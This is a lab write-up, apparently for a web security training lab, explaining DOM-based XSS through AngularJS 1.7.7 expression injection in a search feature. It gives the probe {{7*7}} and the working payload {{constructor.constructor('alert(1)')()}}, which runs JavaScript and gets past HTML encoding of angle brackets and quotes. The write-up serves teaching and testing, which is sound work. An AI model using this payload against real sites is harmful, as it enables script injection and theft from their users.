## Lab Information

- **Type:** DOM-based XSS
    
- **Context:** AngularJS expression
    
- **Functionality:** Search
    
- **Framework:** AngularJS 1.7.7
    
- **Protection:** `<` and `"` are HTML-encoded
    
- **Goal:** Execute an AngularJS expression that calls `alert()`.
    

---

## 1. Lab Description

The application contains a **DOM-based XSS vulnerability** in the search functionality.

The vulnerable page uses AngularJS:

```html
<script type="text/javascript" src="/resources/js/angular_1-7-7.js"></script>
```

Because AngularJS processes expressions inside `{{ }}`, user-controlled input can potentially be interpreted as an AngularJS expression instead of plain text.

The lab also HTML-encodes:

```text
<
"
```

Therefore, a traditional HTML XSS payload is not the intended approach.

---

## 2. Identify AngularJS

I first inspected the page source and found:

```html
<script type="text/javascript" src="/resources/js/angular_1-7-7.js"></script>
```

This indicates that the application is using **AngularJS**.

This is an important clue because AngularJS evaluates expressions such as:

```text
{{ expression }}
```

---

## 3. Test AngularJS Expression Evaluation

I tested:

```text
{{7*7}}
```

The application returned:

```text
49
```

This confirmed that my input was being evaluated as an AngularJS expression.

### Important observation

The input:

```text
{{7*7}}
```

was not displayed literally.

Instead:

```text
7 * 7
   ↓
AngularJS evaluates expression
   ↓
49
```

Therefore, we have confirmed an **AngularJS expression injection**.

---

# 4. From Expression Evaluation to XSS

Once AngularJS expression evaluation was confirmed, I needed to find a way to reach JavaScript execution.

The successful payload was:

```javascript
{{constructor.constructor('alert(1)')()}}
```

This caused:

```text
alert(1)
```

to execute and solved the lab.

---

# 5. Payload Breakdown

The payload:

```javascript
{{constructor.constructor('alert(1)')()}}
```

can be understood in stages.

### Step 1 — AngularJS expression

```text
{{ ... }}
```

Tells AngularJS to evaluate the content as an expression.

---

### Step 2 — `constructor`

```javascript
constructor
```

AngularJS expressions expose object properties that can be used to reach a constructor.

---

### Step 3 — `constructor.constructor`

```javascript
constructor.constructor
```

This can be used to reach the JavaScript `Function` constructor.

Conceptually:

```javascript
Function(...)
```

allows JavaScript source code to be constructed dynamically.

---

### Step 4 — Create the function

```javascript
constructor.constructor('alert(1)')
```

This creates a function whose body is:

```javascript
alert(1)
```

---

### Step 5 — Execute it

The final:

```javascript
()
```

invokes the generated function.

So the overall flow is:

```text
AngularJS expression
        ↓
constructor
        ↓
constructor.constructor
        ↓
Function(...)
        ↓
create function containing alert(1)
        ↓
()
        ↓
alert(1)
```

---

# 6. Why HTML Encoding Didn't Prevent the Attack

The lab description says:

> Angle brackets and double quotes are HTML-encoded.

That means payloads relying on HTML markup such as:

```html
<script>alert(1)</script>
```

are not the intended solution.

But the successful payload does not require:

```text
<
>
"
```

It uses AngularJS expression syntax:

```text
{{ ... }}
```

and JavaScript expression evaluation.

Therefore:

```text
HTML encoding
      ↓
doesn't stop AngularJS expression evaluation
```

---

# 7. Attack Flow

```text
Search input
     ↓
DOM processes user-controlled value
     ↓
AngularJS processes {{ }}
     ↓
AngularJS expression evaluation
     ↓
{{7*7}}
     ↓
49
     ↓
Expression injection confirmed
     ↓
constructor.constructor(...)
     ↓
JavaScript Function constructor
     ↓
alert(1)
     ↓
XSS
```

---

# 8. Testing Methodology

When you suspect AngularJS expression injection:

### Step 1 — Identify AngularJS

Look for:

```html
angular.js
angular.min.js
```

or AngularJS-specific attributes such as:

```text
ng-app
ng-controller
ng-model
ng-bind
```

---

### Step 2 — Test expression evaluation

Use a harmless mathematical expression:

```text
{{7*7}}
```

If the output becomes:

```text
49
```

you have confirmed AngularJS expression evaluation.

---

### Step 3 — Determine whether JavaScript execution is possible

Once expression evaluation is confirmed, investigate whether the AngularJS expression context can access JavaScript functionality.

In this lab, the working technique was:

```javascript
{{constructor.constructor('alert(1)')()}}
```

---

# 9. Important Lessons

### AngularJS expression injection ≠ normal HTML XSS

Don't immediately start with:

```html
<script>
<img>
<svg>
```

If AngularJS is evaluating the input, first test:

```text
{{7*7}}
```

---

### Mathematical expressions are useful probes

A payload such as:

```text
{{7*7}}
```

is safe and immediately tells you whether AngularJS is evaluating the input.

Other harmless examples include:

```text
{{1+1}}
```

```text
{{10-3}}
```

---

### HTML encoding doesn't necessarily stop DOM XSS

Encoding:

```text
<
>
"
```

can stop HTML injection but doesn't necessarily stop execution in another JavaScript framework/context.

Always identify the **actual sink and parser** processing your input.

---

## Final Payload

```javascript
{{constructor.constructor('alert(1)')()}}
```

## Key Takeaway

**When user input is evaluated as an AngularJS expression, HTML encoding alone is not sufficient protection. First confirm expression evaluation with a harmless expression such as `{{7*7}}`, then analyze what JavaScript functionality is reachable from that expression context.**